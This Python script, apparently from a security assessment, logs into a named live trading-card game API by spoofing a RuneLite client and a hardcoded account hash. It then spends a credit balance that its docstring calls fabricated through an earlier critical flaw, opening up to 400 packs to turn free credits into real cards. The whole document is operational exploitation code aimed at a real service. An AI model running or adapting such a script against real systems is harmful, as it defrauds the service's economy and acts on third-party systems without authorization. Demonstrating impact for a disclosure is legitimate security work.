"""Spend the fabricated balance from Critical #1 on pack opens.

This is a SPEND script, not a finding. The spend path was already verified
robust: price overrides, cross-account requestIds and pack races were all
rejected or deduplicated. The server picks the price, not us.

What this demonstrates: fabricated credits convert 1:1 into real cards.
220,000 credits bought with nothing becomes a real collection.
"""
import json
import sys
import time
import urllib.error
import urllib.request
import uuid
from collections import Counter

API = "https://api.osrs-tcg.net/api/v1"
UA = "RuneLite/1.7.14"
AH = "1429858281284621905"
NAME = "mockBase"


def call(method, path, body=None, token=None, cap=400000, timeout=25):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(API + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    r.add_header("Accept", "application/json")
    r.add_header("User-Agent", UA)
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as x:
            return x.status, x.read().decode("utf-8", "replace")[:cap]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")[:cap]
    except Exception as e:
        return 0, str(e)[:120]


def jcall(method, path, body=None, token=None):
    st, b = call(method, path, body, token)
    try:
        return st, json.loads(b)
    except Exception:
        return st, b


def tok():
    st, j = jcall("POST", "/auth/pair/start", {
        "displayName": NAME, "accountHash": AH, "profileKeyHash": "de" * 32})
    return j.get("accessToken") if isinstance(j, dict) else None


T = tok()
st, cat = jcall("GET", "/packs", None, T)
if st != 200:
    print(f"/packs failed: {st}")
    raise SystemExit(1)
CV = cat["catalogVersion"]
packs = sorted(cat["packs"], key=lambda p: p["price"])
st, sj = jcall("GET", "/me/state", None, T)
start_credits = sj["economy"]["credits"]
start_rev = sj["economy"]["revision"]

print("=" * 70)
print(f"Pack spend  ->  {NAME} ({AH})")
print("=" * 70)
print(f"  credits      : {start_credits:,}")
print(f"  revision     : {start_rev}")
print(f"  catalog      : {CV[:26]}...")
print(f"  packs        : {len(packs)}  "
      f"(cheapest {packs[0]['id']} @ {packs[0]['price']:,})")

# Spend the cheapest packs first: maximises pack count for the same credits.
opening = 0
spent = 0
cards = Counter()
errors = 0
print("\n  opening cheapest packs until the balance is exhausted")

while True:
    st, s = jcall("GET", "/me/state", None, T)
    if st != 200:
        print(f"  state read failed: {st}")
        break
    credits = s["economy"]["credits"]
    affordable = [p for p in packs if p["price"] <= credits]
    if not affordable:
        print(f"\n  balance below cheapest pack ({packs[0]['price']:,})")
        break
    p = affordable[0]
    st, r = jcall("POST", "/packs/open", {
        "packId": p["id"],
        "clientRequestId": str(uuid.uuid4()),
        "catalogVersion": CV,
        "accountHash": AH}, T)
    if st != 200:
        errors += 1
        msg = r.get("error", {}).get("message", str(r)[:60]) if isinstance(r, dict) else str(r)[:60]
        print(f"  HTTP {st}: {msg}")
        if errors > 5:
            print("  aborting after repeated errors")
            break
        time.sleep(1.5)
        continue
    opening += 1
    got = r.get("cards") or []
    for c in got:
        cards[c.get("displayName") or c.get("id") or "?"] += 1
    after = r.get("credits")
    if opening % 10 == 0:
        print(f"    [{opening:3d}] {p['id']:22s} cards+{len(got):2d}  "
              f"balance {after:,}")
    if opening >= 400:
        print("  safety cap (400 opens) reached")
        break
    time.sleep(0.12)

print("\n" + "=" * 70)
print("  final state")
print("=" * 70)
st, s = jcall("GET", "/me/state", None, T)
if st != 200:
    code = s.get("error", {}).get("code", "?") if isinstance(s, dict) else "?"
    msg = s.get("error", {}).get("message", str(s)[:80]) if isinstance(s, dict) else str(s)[:80]
    print(f"  /me/state -> HTTP {st} {code}: {msg}")
    print(f"  packs opened : {opening}")
    print(f"  cards pulled : {sum(cards.values())}")
    print("  account is no longer readable - final economy unknown.")
else:
    e = s["economy"]
    print(f"  packs opened    : {opening}")
    print(f"  errors          : {errors}")
    print(f"  credits left    : {e['credits']:,}")
    print(f"  openedPacks     : {e['openedPacks']}")
    print(f"  revision        : {start_rev} -> {e['revision']}")
    print(f"  distinct cards  : {len(cards)}")
    print(f"  card instances  : {sum(cards.values())}")
if cards:
    print("\n  most common pulls:")
    for n, c in cards.most_common(8):
        print(f"    {n:34s} x{c}")